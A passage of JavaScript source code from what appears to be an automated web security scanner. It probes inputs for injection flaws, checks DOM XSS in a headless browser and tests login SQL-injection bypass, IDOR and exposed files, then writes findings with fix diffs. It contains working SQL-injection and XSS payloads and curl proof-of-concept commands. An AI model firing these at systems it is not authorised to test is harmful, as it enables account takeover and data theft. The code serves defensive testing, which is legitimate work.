                result, "A deserialization error or class-loading reference was observed.", {
                  wstg: ["WSTG-INPV-11"], owasp: ["A08"], cwe: ["CWE-502"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && /pdf|report|template|tex|document|export/i.test(name)) {
          for (const payload of payloads.latex.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeLatex(result.body)) {
              addFinding(`web.input.latex.${pointLabel}`, `LaTeX injection in ${name}`, "high",
                `A LaTeX command sent through ${name} reached a TeX renderer or returned local file content.`,
                "Do not compile untrusted LaTeX. Disable shell escape, restrict file access, and pass values as escaped data.",
                result, "A TeX renderer or local file content was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-94"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && /graphql/i.test(`${new URL(ctx.target.href).pathname} ${name}`)) {
          for (const payload of payloads.graphql.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeGraphql(result.body)) {
              addFinding(`web.input.graphql.${pointLabel}`, `GraphQL introspection or injection in ${name}`, "medium",
                `A GraphQL query sent through ${name} returned schema metadata or a GraphQL parser response.`,
                "Disable introspection in production and validate query documents against an allow-list.",
                result, "GraphQL schema or parser output was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-74"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && /prompt|chat|message|assistant|completion|\bai\b/i.test(name)) {
          for (const payload of payloads.prompt.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikePromptInjection(result.body, "HELIOSCAN_PROMPT")) {
              addFinding(`web.input.prompt.${pointLabel}`, `Prompt injection in ${name}`, "medium",
                `A prompt-injection payload sent through ${name} caused the model to return the test marker.`,
                "Treat retrieved and user content as untrusted data, isolate instructions from data, and enforce output controls.",
                result, "The prompt-injection marker was returned.", {
                  wstg: [], owasp: ["LLM01"], cwe: ["CWE-1426"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && /log|message|msg|user|agent/i.test(name)) {
          for (const payload of payloads.log.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeLogInjection(result.body, "HELIOSCAN_LOG")) {
              addFinding(`web.input.log.${pointLabel}`, `Log injection in ${name}`, "medium",
                `A newline payload sent through ${name} was reflected or logged with the test marker, allowing forged log entries.`,
                "Encode CR/LF and control characters before logging user-controlled values; use structured logging.",
                result, "The log-injection marker was observed.", {
                  wstg: ["WSTG-INPV-15"], owasp: ["A03"], cwe: ["CWE-117"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (point.kind === "query") {
          hppTested = true;
          const duplicate = payloads.xss[0];
          const result = await probeDuplicateInput(ctx, point, "1", duplicate);
          if (looksLikeReflection(result.body, duplicate)) {
            addFinding(`web.input.hpp.${pointLabel}`, `HTTP parameter pollution in ${name}`, "medium",
              `A duplicate ${name} parameter reached a reflected sink. Some frameworks use the first value for validation and the last value for the action, which can bypass checks.`,
              "Reject ambiguous duplicate parameters, or use the same parsed value for validation and execution.",
              result, "The duplicate parameter value was reflected.", {
                wstg: ["WSTG-INPV-04"], owasp: ["A03"], cwe: ["CWE-235"], confidence: "medium",
              });
          }
        }
        if (point.kind === "query" && /csv|export|download|report|spreadsheet|sheet|invoice|backup/i.test(`${name} ${new URL(ctx.target.href).pathname}`)) {
          for (const payload of payloads.csv.slice(0, 3)) {
            csvTested = true;
            const result = await probeInput(ctx, point, payload);
            const contentType = result.response.headers.get("content-type") || "";
            if (/text\/csv|application\/csv|application\/octet-stream/i.test(contentType) && result.body.includes(payload)) {
              addFinding(`web.input.csv.${pointLabel}`, `CSV formula injection in ${name}`, "high",
                `A spreadsheet formula sent through ${name} was returned in a CSV response. Opening the export in a spreadsheet can execute the formula.`,
                "Prefix cells that begin with =, +, -, or @ with a single quote and quote the field in CSV output.",
                result, "The formula was returned in a CSV response.", {
                  wstg: ["WSTG-INPV-04"], owasp: ["A03"], cwe: ["CWE-1236"], confidence: "high",
                });
              break;
            }
          }
        }
      } catch (error) {
        if (error?.code === "BUDGET") { budgetExhausted = true; break; }
        observations.push({ type: "input.error", point: point.name, message: String(error?.message || error).slice(0, 300) });
      }
    }
  } finally {
    if (callback) await closeServer(callback.server);
  }
  observations.push({
    type: "input.params",
    points: selected.length,
    query_params: queryParams,
    forms: discovered.forms.length,
    marker,
    budget_used: ctx.budget.used,
    budget_max: ctx.budget.max,
    budget_exhausted: budgetExhausted,
    static_points: staticPoints.length,
  });
  const names = selected.map((point) => point.name);
  const coverageClass = (id, tested, reason = null) => ({
    class: id,
    status: tested ? "tested" : "not_applicable",
    ...(tested ? {} : { reason }),
  });
  observations.push({
    type: "input.coverage",
    classes: [
      coverageClass("xss", true),
      coverageClass("sqli", true),
      coverageClass("nosql", true),
      coverageClass("ldap", true),
      coverageClass("xpath", true),
      coverageClass("xslt", true),
      coverageClass("ssti", true),
      coverageClass("command", names.some((name) => isCommandLike(name))),
      coverageClass("ssrf", names.some((name) => isUrlLike(name)) && Boolean(callback)),
      coverageClass("xxe", true),
      coverageClass("jndi", true),
      coverageClass("crlf", true),
      coverageClass("redirect", true),
      coverageClass("traversal", names.some((name) => isFileLike(name))),
      coverageClass("lfi", names.some((name) => isFileLike(name) || isUrlLike(name))),
      coverageClass("deserialization", names.some((name) => /data|state|session|token|cookie|object|payload|view|serialized/i.test(name))),
      coverageClass("latex", names.some((name) => /pdf|report|template|tex|document|export/i.test(name))),
      coverageClass("graphql", /graphql/i.test(`${new URL(ctx.target.href).pathname} ${names.join(" ")}`)),
      coverageClass("prompt", names.some((name) => /prompt|chat|message|assistant|completion|\bai\b/i.test(name))),
      coverageClass("log", names.some((name) => /log|message|msg|user|agent/i.test(name))),
      coverageClass("csv", csvTested, "No export/download sink was discovered in the input points."),
      coverageClass("hpp", hppTested, "No query parameter points were discovered for duplicate-parameter testing."),
    ],
  });
  return {
    status: completionStatus(findings),
    reason: `Probed ${selected.length} injection point(s) with XSS, SQLi (error/boolean/time), NoSQL, LDAP, XPath, XSLT, SSTI, command injection, SSRF, XXE, JNDI, CRLF, redirect, traversal, LFI, deserialization, GraphQL, prompt, log, CSV, and HTTP parameter pollution payloads. Classes with no matching sink are marked not applicable${budgetExhausted ? "; request budget exhausted" : ""}.`,
    observations,
    findings,
  };
}

async function runClient(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  let browser;
  try {
    browser = await chromium.launch({ headless: true, timeout: 30000, args: ["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"] });
    const context = await browser.newContext({ ignoreHTTPSErrors: true });
    const targetUrl = new URL(target.href);
    const cookies = [];
    for (const [host, store] of ctx.jar.entries()) {
      for (const [name, value] of store.entries()) cookies.push({ name, value, domain: host, path: "/" });
    }
    if (cookies.length) await context.addCookies(cookies);
    if (ctx.authHeaders && Object.keys(ctx.authHeaders).length) await context.setExtraHTTPHeaders(ctx.authHeaders);
    const page = await context.newPage();
    const consoleErrors = [];
    const pageErrors = [];
    page.on("console", (message) => { if (message.type() === "error") consoleErrors.push(message.text()); });
    page.on("pageerror", (error) => pageErrors.push(String(error)));
    let navigation = null;
    try {
      navigation = await page.goto(target.href, { waitUntil: "networkidle", timeout: 30000 });
    } catch (error) {
      const reason = describeFetchError(error, target.href);
      observations.push({ type: "client.error", message: reason });
      return { status: "failed", reason, observations, findings };
    }
    if (!navigation || !navigation.ok()) {
      const status = navigation?.status?.();
      const reason = `Chromium could not load the target${status ? ` (HTTP ${status})` : ""}.`;
      observations.push({ type: "client.error", message: reason });
      return { status: "failed", reason, observations, findings };
    }
    await page.waitForTimeout(1000);
    const storage = await page.evaluate(() => ({
      localStorage: Object.fromEntries(Object.entries(localStorage)),
      sessionStorage: Object.fromEntries(Object.entries(sessionStorage)),
      cookies: document.cookie,
      title: document.title,
      scripts: [...document.scripts].map((script) => script.src).filter(Boolean),
      links: [...document.querySelectorAll("a[href]")].map((link) => link.href).slice(0, 50),
      forms: [...document.forms].length,
    })).catch(() => null);
    observations.push({ type: "client.page", status: navigation.status(), title: storage?.title || null, console_errors: consoleErrors.slice(0, 10), page_errors: pageErrors.slice(0, 5), storage: storage ? { localStorage_keys: Object.keys(storage.localStorage), sessionStorage_keys: Object.keys(storage.sessionStorage), cookies: redact(storage.cookies) } : null });
    const responseHeaders = navigation.headers();
    const headerCsp = responseHeaders["content-security-policy"] || null;
    const csp = await page.evaluate(() => {
      const meta = document.querySelector('meta[http-equiv="Content-Security-Policy"]');
      return meta?.getAttribute("content") || null;
    }).catch(() => null) || headerCsp;
    if (!csp) {
      findings.push(finding("web.client.csp", "Content-Security-Policy is absent", "medium", "The page has no Content-Security-Policy. A successful XSS is more likely to execute and reach sensitive DOM data.", "Deploy a strict CSP with nonces or hashes and no unsafe-inline.", evidence(target.href, "GET /", "No CSP header or meta tag observed.", "CSP was absent."), { wstg: ["WSTG-CLNT-01"], owasp: ["A05"], cwe: ["CWE-693"], confidence: "high" }));
    } else if (/unsafe-inline|unsafe-eval|\*/i.test(csp)) {
      findings.push(finding("web.client.csp.weak", "Content-Security-Policy contains weak directives", "medium", `The CSP allows ${/unsafe-inline/i.test(csp) ? "unsafe-inline " : ""}${/unsafe-eval/i.test(csp) ? "unsafe-eval " : ""}${/\*/i.test(csp) ? "wildcard sources" : ""}`.trim() + ". This weakens the main defense against XSS.", "Remove unsafe-inline/unsafe-eval and wildcard sources; use nonces or hashes.", evidence(target.href, "GET /", truncate(csp, 500), "The CSP contained weak directives."), { wstg: ["WSTG-CLNT-01"], owasp: ["A05"], cwe: ["CWE-693"], confidence: "medium" }));
    }
    const clickjack = { xfo: responseHeaders["x-frame-options"] || null, csp: responseHeaders["content-security-policy"] || null };
    if (!clickjack.xfo && !/frame-ancestors/i.test(clickjack.csp || "")) {
      findings.push(finding("web.client.clickjacking", "Page can be framed (clickjacking)", "low", "The page does not send X-Frame-Options or a frame-ancestors CSP directive. It can be embedded in an attacker-controlled page.", "Send X-Frame-Options: DENY or CSP frame-ancestors 'self'.", evidence(target.href, "GET /", "No framing protection observed.", "The page can be framed."), { wstg: ["WSTG-CLNT-09"], owasp: ["A05"], cwe: ["CWE-1021"], confidence: "medium" }));
    }
    const storageSecrets = storage ? [...Object.entries(storage.localStorage), ...Object.entries(storage.sessionStorage)].filter(([, value]) => looksLikeSecret(value)) : [];
    if (storageSecrets.length) {
      findings.push(finding("web.client.storage", "Sensitive data is stored in browser storage", "high", `Browser storage contains ${storageSecrets.length} value(s) that look like credentials or tokens. Any script on the origin can read them.`, "Store tokens in HttpOnly cookies and avoid putting secrets in localStorage/sessionStorage.", evidence(target.href, "GET /", storageSecrets.map(([key, value]) => `${key}=${redact(value).slice(0, 120)}`).join("\n"), "Sensitive storage values were found."), { wstg: ["WSTG-CLNT-12"], owasp: ["A02", "A03"], cwe: ["CWE-922"], confidence: "medium" }));
    }
    const mixed = storage ? storage.scripts.filter((src) => src.startsWith("http://") && target.protocol === "https:") : [];
    if (mixed.length) {
      findings.push(finding("web.client.mixed", "Mixed content is loaded over HTTP", "medium", `${mixed.length} script(s) load over HTTP on an HTTPS page. A network attacker can modify them.`, "Load all resources over HTTPS.", evidence(target.href, "GET /", mixed.slice(0, 5).join("\n"), "HTTP scripts were found."), { wstg: ["WSTG-CRYP-03"], owasp: ["A02"], cwe: ["CWE-319"], confidence: "high" }));
    }
    // DOM XSS: try query-string, fragment, and hash-router payloads. SPAs often
    // read the search term from the hash route rather than the URL query.
    const imgPayload = `<img src=x onerror="window.__ss_xss=1">`;
    const iframePayload = `<iframe src="javascript:window.__ss_xss=1">`;
    const svgPayload = `<svg/onload=window.__ss_xss=1>`;
    const scriptPayload = `"><script>window.__ss_xss=1</script>`;
    const jsPayload = `javascript:window.__ss_xss=1`;
    const attrPayload = `'><img src=x onerror=window.__ss_xss=1>`;
    const domCandidates = [
      { name: "hash-router-search", url: `${target.origin}/#/search?q=${encodeURIComponent(imgPayload)}` },
      { name: "hash-router-search-iframe", url: `${target.origin}/#/search?q=${encodeURIComponent(iframePayload)}` },
      { name: "hash-router-search-svg", url: `${target.origin}/#/search?q=${encodeURIComponent(svgPayload)}` },
      { name: "hash-router-search-script", url: `${target.origin}/#/search?q=${encodeURIComponent(scriptPayload)}` },
      { name: "query-q", url: (() => { const url = new URL(target.href); url.searchParams.set("q", imgPayload); return url.href; })() },
      { name: "query-q-svg", url: (() => { const url = new URL(target.href); url.searchParams.set("q", svgPayload); return url.href; })() },
      { name: "query-q-script", url: (() => { const url = new URL(target.href); url.searchParams.set("q", scriptPayload); return url.href; })() },
      { name: "query-q-js", url: (() => { const url = new URL(target.href); url.searchParams.set("q", jsPayload); return url.href; })() },
      { name: "query-q-attr", url: (() => { const url = new URL(target.href); url.searchParams.set("q", attrPayload); return url.href; })() },
      { name: "hash", url: (() => { const url = new URL(target.href); url.hash = `#${imgPayload}`; return url.href; })() },
      { name: "hash-svg", url: (() => { const url = new URL(target.href); url.hash = `#${svgPayload}`; return url.href; })() },
    ];
    for (const candidate of domCandidates) {
      await page.goto("about:blank").catch(() => null);
      await page.goto(candidate.url, { waitUntil: "networkidle", timeout: 30000 }).catch(() => null);
      await page.waitForTimeout(1500);
      const domXss = await page.evaluate(() => Boolean(window.__ss_xss)).catch(() => false);
      if (!domXss) continue;
      findings.push(finding("web.client.domxss", "DOM-based cross-site scripting", "high", `The ${candidate.name} input was written into the DOM and executed the injected handler. An attacker can run script in a victim's browser.`, "Avoid unsafe DOM sinks; use textContent and contextual encoding; add a strict CSP.", evidence(candidate.url, `GET ${candidate.url.replace(target.origin, "")}`, "window.__ss_xss was set by the payload.", "The DOM XSS marker executed."), { wstg: ["WSTG-CLNT-01"], owasp: ["A03"], cwe: ["CWE-79"], confidence: "high", proof_of_concept: { type: "browser", title: "DOM-based XSS", language: "text", code: candidate.url, expected_vulnerable: "The injected handler executes and sets window.__ss_xss.", expected_fixed: "The payload is encoded or sanitized.", safety: "read_only", status: "ready_for_manual_validation", confidence: "high", preconditions: ["Authorized target."], steps: ["Open the crafted URL in a browser.", "Check whether the payload executes."], notes: [], cleanup: [] } }));
      break;
    }
    await context.close();
  } catch (error) {
    observations.push({ type: "client.error", message: String(error?.message || error) });
  } finally {
    try { await browser?.close(); } catch { /* ignore */ }
  }
  return { status: completionStatus(findings), reason: "Loaded the target in Chromium and inspected DOM, storage, CSP, framing, mixed content, and DOM XSS.", observations, findings };
}

function tokenFromJson(body) {
  try {
    const parsed = JSON.parse(String(body || ""));
    return parsed?.authentication?.token
      || parsed?.token
      || parsed?.accessToken
      || parsed?.access_token
      || parsed?.data?.token
      || null;
  } catch {
    return null;
  }
}

async function runApiPentest(ctx) {
  const observations = [];
  const findings = [];
  const origin = ctx.target.origin;
  const send = async (url, options = {}) => {
    try {
      return await request(url, { ...ctx, ...options, follow: options.follow ?? 0 });
    } catch {
      return null;
    }
  };

  // Login SQL injection. Try the common JSON login shapes and only claim a
  // finding when the response contains an actual token.
  const loginPaths = ["/rest/user/login", "/api/login", "/api/auth/login", "/rest/login", "/login"];
  const loginShapes = [
    { email: "helio-scan@invalid.test", password: "invalid" },
    { username: "helio-scan", password: "invalid" },
  ];
  const loginPayloads = ["' OR 1=1--", "' OR '1'='1", "admin'--", "' OR 1=1#"];
  for (const path of loginPaths) {
    const url = new URL(path, origin).href;
    let reachable = false;
    for (const shape of loginShapes) {
      const baseline = await send(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(shape),
      });
      if (!baseline) continue;
      // Invalid credentials often return an HTML error page even when the
      // successful SQL-injection response is JSON. Do not gate the probe on
      // the baseline content type.
      reachable = true;
      for (const payload of loginPayloads) {
        const body = JSON.stringify({ ...shape, [Object.keys(shape)[0]]: payload });
        const result = await send(url, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body,
        });
        observations.push({ type: "api.login_probe", path, field: Object.keys(shape)[0], payload, status: result?.response?.status || null, token: Boolean(tokenFromJson(result?.body || "")) });
        if (!result) continue;
        const token = tokenFromJson(result.body);
        if (result.response.status >= 200 && result.response.status < 300 && token) {
          ctx.loggedIn = true;
          ctx.authToken = token;
          ctx.authHeaders.Authorization = `Bearer ${token}`;
          observations.push({ type: "api.login_sqli", path, status: result.response.status, token: true });
          const loginFinding = finding(
            "web.api.login.sqli",
            "SQL injection in the login endpoint bypasses authentication",
            "critical",
            `The login endpoint accepted the payload ${payload} and returned an authentication token. An attacker can sign in as another user, including an administrator, without knowing the password.`,
            "Use parameterized queries for authentication. Never concatenate the submitted email or username into SQL. Return a generic invalid-credentials response.",
            evidence(url, `POST ${url}\n${redact(body)}`, `HTTP ${result.response.status}\n${truncate(redact(result.body), 900)}`, "The SQL-injection login payload returned a token."),
            {
              wstg: ["WSTG-ATHN-01", "WSTG-INPV-05"],
              owasp: ["A03", "A07"],
              cwe: ["CWE-89"],
              confidence: "high",
              proof_of_concept: {
                type: "http",
                title: "SQL-injection authentication bypass",
                language: "bash",
                code: `curl -sS -i -X POST '${url}' -H 'Content-Type: application/json' --data '${body.replace(/'/g, `'\\''`)}'`,
                expected_vulnerable: "The endpoint returns an authentication token for an attacker-controlled account.",
                expected_fixed: "The endpoint returns HTTP 401 and no token.",
                safety: "read_only",
                status: "executed",
                confidence: "high",
                preconditions: ["Authorized test instance."],
                steps: ["Send the JSON login payload.", "Inspect the response for a JWT or session token."],
              },
            },
          );
          loginFinding.remediation = { kind: "patch", status: "needs_validation", summary: "Bind the submitted email/username as a parameter; never concatenate it into the authentication query.", diff: `--- a/server/auth.js\n+++ b/server/auth.js\n@@\n- const sql = "SELECT * FROM Users WHERE email = '" + email + "'";\n- const user = db.get(sql);\n+ const sql = "SELECT * FROM Users WHERE email = ?";\n+ const user = db.get(sql, [email]);` };
          findings.push(loginFinding);
          break;
        }
      }
      if (findings.some((item) => item.key === "web.api.login.sqli")) break;
    }
    if (reachable) break;
  }

  // Authenticated access-control checks. Register a disposable normal user so
  // object-level authorization is tested with a non-admin session.
  let accessToken = ctx.authToken || null;
  let accessMode = accessToken ? "admin-sqli" : null;
  let accessPayload = accessToken ? (jwtInfo(accessToken)?.payload || {}) : {};
  if (ctx.allowStateChanging) {
    const email = `helio-scan-${crypto.randomBytes(5).toString("hex")}@example.test`;
    const password = `HelioScan!${crypto.randomBytes(18).toString("base64url")}`;
    const securityAnswer = crypto.randomBytes(12).toString("hex");
    const registered = await send(`${origin}/api/Users`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email, password, passwordRepeat: password, securityQuestion: { id: 1 }, securityAnswer }),
    });
    if (registered && [200, 201].includes(registered.response.status)) {
      const login = await send(`${origin}/rest/user/login`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email, password }),
      });
      const token = login ? tokenFromJson(login.body) : null;
      if (token) {
        accessToken = token;
        accessMode = "normal-user";
        accessPayload = jwtInfo(token)?.payload || {};
        observations.push({ type: "api.normal_user", email, created: true, status: login.response.status });
      }
    }
  }
  if (accessToken) {
    const data = accessPayload.data || {};
    if (data.password || accessPayload.password) {
      findings.push(finding(
        "web.api.jwt.sensitive_payload",
        "JWT payload exposes the user's password hash",
        "high",
        "The signed JWT contains the user's password hash and other sensitive account fields. Anyone who obtains the token can read the hash and use it for offline cracking or credential stuffing.",
        "Do not put password hashes, internal fields, or secrets in the JWT payload. Use an opaque session or include only the subject and minimal claims.",
        evidence(`${origin}/rest/user/login`, "JWT payload decode", truncate(redact(JSON.stringify(data, null, 2)), 800), "The decoded JWT contained a password hash."),
        { wstg: ["WSTG-SESS-01", "WSTG-ATHN-05"], owasp: ["A02", "A07"], cwe: ["CWE-522", "CWE-200"], confidence: "high" },
      ));
      findings[findings.length - 1].remediation = { kind: "patch", status: "needs_validation", summary: "Remove password hashes and internal account fields from the JWT payload.", diff: `--- a/server/auth.js\n+++ b/server/auth.js\n@@\n- jwt.sign({ data: user }, secret);\n+ jwt.sign({ sub: user.id, role: user.role }, secret, { expiresIn: "15m" });` };
    }
    const users = await send(`${origin}/api/Users`, { headers: { Authorization: `Bearer ${accessToken}` } });
    if (users && users.response.status === 200 && /^\s*[\[{]/.test(users.body)) {
      let rows = [];
      try { const json = JSON.parse(users.body); rows = Array.isArray(json) ? json : json.data || []; } catch { rows = []; }
      if (Array.isArray(rows) && rows.length > 1 && rows.some((row) => row && (row.email || row.role))) {
        const sample = rows.slice(0, 5).map((row) => ({ id: row.id, email: row.email, role: row.role }));
        findings.push(finding(
          "web.api.users.directory",
          "Any authenticated user can read the full user directory",
          accessMode === "normal-user" ? "critical" : "high",
          "A normal user token returned every user's email, role, and account metadata. This enables user enumeration, privilege mapping, and targeted account attacks.",
          "Authorize the user-directory endpoint by role and return only the caller's record. Never expose password hashes, tokens, or other users' emails.",
          evidence(`${origin}/api/Users`, `GET /api/Users with ${accessMode} token`, truncate(redact(JSON.stringify(sample, null, 2)), 800), "The user directory was returned."),
          { wstg: ["WSTG-ATHZ-01", "WSTG-ATHZ-02"], owasp: ["A01"], cwe: ["CWE-639", "CWE-200"], confidence: "high" },
        ));
        findings[findings.length - 1].remediation = { kind: "patch", status: "needs_validation", summary: "Require an admin role and return only the caller's record for normal users.", diff: `--- a/server/routes/users.js\n+++ b/server/routes/users.js\n@@\n- app.get("/api/Users", listUsers);\n+ app.get("/api/Users", requireRole("admin"), listUsers);` };
      }
    }
    const ownBid = Number(accessPayload.bid) || null;
    const ownId = Number(data.id) || null;
    for (const basketId of [1, 2, 3].filter((id) => id !== ownBid)) {
      const basket = await send(`${origin}/rest/basket/${basketId}`, { headers: { Authorization: `Bearer ${accessToken}` } });
      if (!basket || basket.response.status !== 200) continue;
      let basketData = null;
      try { basketData = JSON.parse(basket.body)?.data || null; } catch { basketData = null; }
      if (basketData && Number(basketData.UserId) && Number(basketData.UserId) !== ownId) {
        findings.push(finding(
          "web.api.basket.idor",
          "Basket object is accessible to another user",
          "high",
          `A ${accessMode} token for user ${ownId} read basket ${basketId}, which belongs to user ${basketData.UserId}. The API does not enforce object-level ownership.`,
          "Scope every basket query to the authenticated user and return 404 for objects the caller does not own.",
          evidence(`${origin}/rest/basket/${basketId}`, `GET /rest/basket/${basketId} with user ${ownId} token`, truncate(redact(basket.body), 800), "Another user's basket was returned."),
          { wstg: ["WSTG-ATHZ-01", "WSTG-ATHZ-02"], owasp: ["A01"], cwe: ["CWE-639"], confidence: "high" },
        ));
        findings[findings.length - 1].remediation = { kind: "patch", status: "needs_validation", summary: "Scope basket lookups to the authenticated user.", diff: `--- a/server/routes/basket.js\n+++ b/server/routes/basket.js\n@@\n- Basket.findByPk(req.params.id)\n+ Basket.findOne({ where: { id: req.params.id, UserId: req.user.id } })` };
        break;
      }
    }
    if (ownId && ownId !== 1) {
      const user = await send(`${origin}/api/Users/1`, { headers: { Authorization: `Bearer ${accessToken}` } });
      if (user && user.response.status === 200) {
        let userData = null;
        try { userData = JSON.parse(user.body)?.data || null; } catch { userData = null; }
        if (userData && Number(userData.id) === 1 && Number(userData.id) !== ownId) {
          findings.push(finding(
            "web.api.user.idor",
            "Another user's account object is accessible",
            "high",
            `A ${accessMode} token for user ${ownId} read the account record for user 1 (${userData.email || "another user"}).`,
            "Enforce object-level authorization on user records and return only the caller's own account.",
            evidence(`${origin}/api/Users/1`, `GET /api/Users/1 with user ${ownId} token`, truncate(redact(user.body), 800), "Another user's account was returned."),
            { wstg: ["WSTG-ATHZ-01", "WSTG-ATHZ-02"], owasp: ["A01"], cwe: ["CWE-639", "CWE-200"], confidence: "high" },
          ));
          findings[findings.length - 1].remediation = { kind: "patch", status: "needs_validation", summary: "Authorize user-record reads and return only the caller's own account.", diff: `--- a/server/routes/users.js\n+++ b/server/routes/users.js\n@@\n- app.get("/api/Users/:id", getUser);\n+ app.get("/api/Users/:id", requireSelfOrAdmin("id"), getUser);` };
        }
      }
    }
  }

  // SQL injection in search/query endpoints. The response must contain a real
  // database error, not just a generic 500.
  const searchPaths = ["/rest/products/search", "/api/Products/search", "/api/products/search", "/rest/search", "/api/search"];
  const searchPayloads = ["'", "apple'", "' OR 1=1--", "') OR 1=1--"];
  for (const path of searchPaths) {
    const baseline = await send(new URL(`${path}?q=apple`, origin).href);
    if (!baseline || baseline.response.status !== 200) continue;
    for (const payload of searchPayloads) {
      const probeUrl = new URL(path, origin);
      probeUrl.searchParams.set("q", payload);
      const result = await send(probeUrl.href);
      if (!result) continue;
      if (looksLikeSqlError(result.body) || /SQLITE_ERROR|SequelizeDatabaseError|unrecognized token/i.test(result.body)) {
        observations.push({ type: "api.sqli", path, parameter: "q", status: result.response.status });
        const searchFinding = finding(
          "web.api.search.sqli",
          "SQL injection in the product search parameter",
          "critical",
          `The search endpoint concatenated the q parameter into SQL. The payload ${payload} produced a database error and can be extended to UNION-based extraction of users, password hashes, and order data.`,
          "Use parameterized queries or an ORM query builder with bound values. Suppress database errors and validate the search term.",
          evidence(probeUrl.href, `GET ${probeUrl.href}`, `HTTP ${result.response.status}\n${truncate(result.body, 1200)}`, "The search payload produced a SQLite error."),
          {
            wstg: ["WSTG-INPV-05"],
            owasp: ["A03"],
            cwe: ["CWE-89"],
            confidence: "high",
            proof_of_concept: {
              type: "http",
              title: "UNION/error-based SQL injection in search",
              language: "bash",
              code: `curl -sS -i '${probeUrl.href}'`,
              expected_vulnerable: "The response contains a SQLite syntax error.",
              expected_fixed: "The response is a normal search result or a generic error.",
              safety: "read_only",
              status: "executed",
              confidence: "high",
              preconditions: ["Authorized test instance."],
              steps: ["Send the search payload.", "Inspect the response for a database error.", "Extend with UNION SELECT to enumerate the schema."],
            },
          },
        );
        searchFinding.remediation = { kind: "patch", status: "needs_validation", summary: "Use a bound parameter for the search term and suppress database errors.", diff: `--- a/server/search.js\n+++ b/server/search.js\n@@\n- const sql = "SELECT * FROM Products WHERE name LIKE '%" + q + "%'";\n- db.all(sql);\n+ const sql = "SELECT * FROM Products WHERE name LIKE ?";\n+ db.all(sql, ["%" + q + "%"]);` };
        findings.push(searchFinding);
        break;
      }
    }
    if (findings.some((item) => item.key === "web.api.search.sqli")) break;
  }

  // Directory listings that expose backup, key, or confidential documents.
  const listing = await send(new URL("/ftp", origin).href);
  if (listing && listing.response.status === 200 && /<title>listing directory/i.test(listing.body)) {
    const links = [...String(listing.body).matchAll(/href="([^"]+)"/gi)].map((match) => match[1]).filter(Boolean);
    for (const href of links.slice(0, 30)) {
      if (!/\.(?:md|pdf|kdbx|bak|zip|json|yml|yaml|txt)$/i.test(href)) continue;
      const relativeHref = href.startsWith("ftp/") ? href.slice(4) : href;
      const fileUrl = new URL(relativeHref, new URL("/ftp/", origin)).href;
      const file = await send(fileUrl);
      if (!file || file.response.status !== 200) continue;
      const critical = /\.(?:kdbx|bak|zip)$/i.test(href);
      findings.push(finding(
        `web.exposure.ftp.${href.replace(/[^a-z0-9]+/gi, ".")}`,
        `Sensitive file exposed through the FTP listing: ${href}`,
        critical ? "critical" : "medium",
        critical
          ? `The file ${href} is directly downloadable. Backup, key, and archive files can contain credentials, source code, or full application data.`
          : `The confidential file ${href} is directly downloadable from the public FTP listing.`,
        "Remove public directory listings and move confidential documents behind authentication. Never store backups or key databases in a web-accessible directory.",
        evidence(fileUrl, `GET ${fileUrl}`, /[\u0000-\u0008]/.test(String(file.body || "")) ? `[binary file, ${Buffer.byteLength(String(file.body || ""), "utf8")} bytes]` : truncate(redact(file.body), 800), "The file was returned by the public listing."),
        {
          wstg: ["WSTG-CONF-02", "WSTG-CONF-04"],
          owasp: ["A01", "A05"],
          cwe: ["CWE-200", "CWE-538"],
          confidence: "high",
          proof_of_concept: {
            type: "http",
            title: "Download the exposed file",
            language: "bash",
            code: `curl -sS -o '${href.split("/").pop()}' '${fileUrl}'`,
            expected_vulnerable: "The file downloads successfully.",
            expected_fixed: "The file returns 403 or 404.",
            safety: "read_only",
            status: "executed",
            confidence: "high",
            preconditions: ["Authorized test instance."],
            steps: ["Request the file from the listing.", "Inspect the downloaded content."],
          },
        },
      ));
    }
  }

  return { observations, findings };
}

async function runApi(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const headers = { ...(ctx.authHeaders || {}), ...(ctx.auth?.headers || {}) };
  const cookie = cookieHeader(ctx.jar, target);
  if (cookie) headers.Cookie = cookie;
  const baseline = await baselineFor(ctx);
  if (!baseline) {
    return { status: "failed", reason: "The target was not reachable; API paths were not tested.", observations, findings };
  }
  const docs = ["/openapi.json", "/swagger.json", "/api-docs", "/v3/api-docs", "/swagger-ui.html", "/swagger-ui/", "/graphql"];
  for (const path of docs) {
    try {
      const result = await request(new URL(path, target.origin).href, { ...ctx, headers, follow: 3 });
      if (result.response.status !== 200 || isSpaFallback(result, baseline)) continue;
      if (!looksLikeApiDoc(path, result)) continue;
      observations.push({ type: "api.docs", path, status: 200, excerpt: truncate(result.body, 400) });
      findings.push(finding(`web.exposure.${path.replace(/[^a-z0-9]+/gi, ".")}`, `API documentation is exposed: ${path}`, "medium", "API documentation or a GraphQL endpoint is reachable. It can reveal routes, parameters, schemas, and authorization expectations.", "Require authentication for API documentation and disable introspection in production.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(redact(result.body), 800), "The API documentation endpoint returned a real document."), { wstg: ["WSTG-APIT-01"], owasp: ["A05"], cwe: ["CWE-200"], confidence: "high" }));
    } catch { /* ignore */ }
  }
  try {
    const graphql = await request(new URL("/graphql", target.origin).href, { ...ctx, method: "POST", headers: { ...headers, "Content-Type": "application/json" }, body: JSON.stringify({ query: "{__schema{types{name}}}" }), follow: 3 });
    const graphqlBody = String(graphql.body || "");
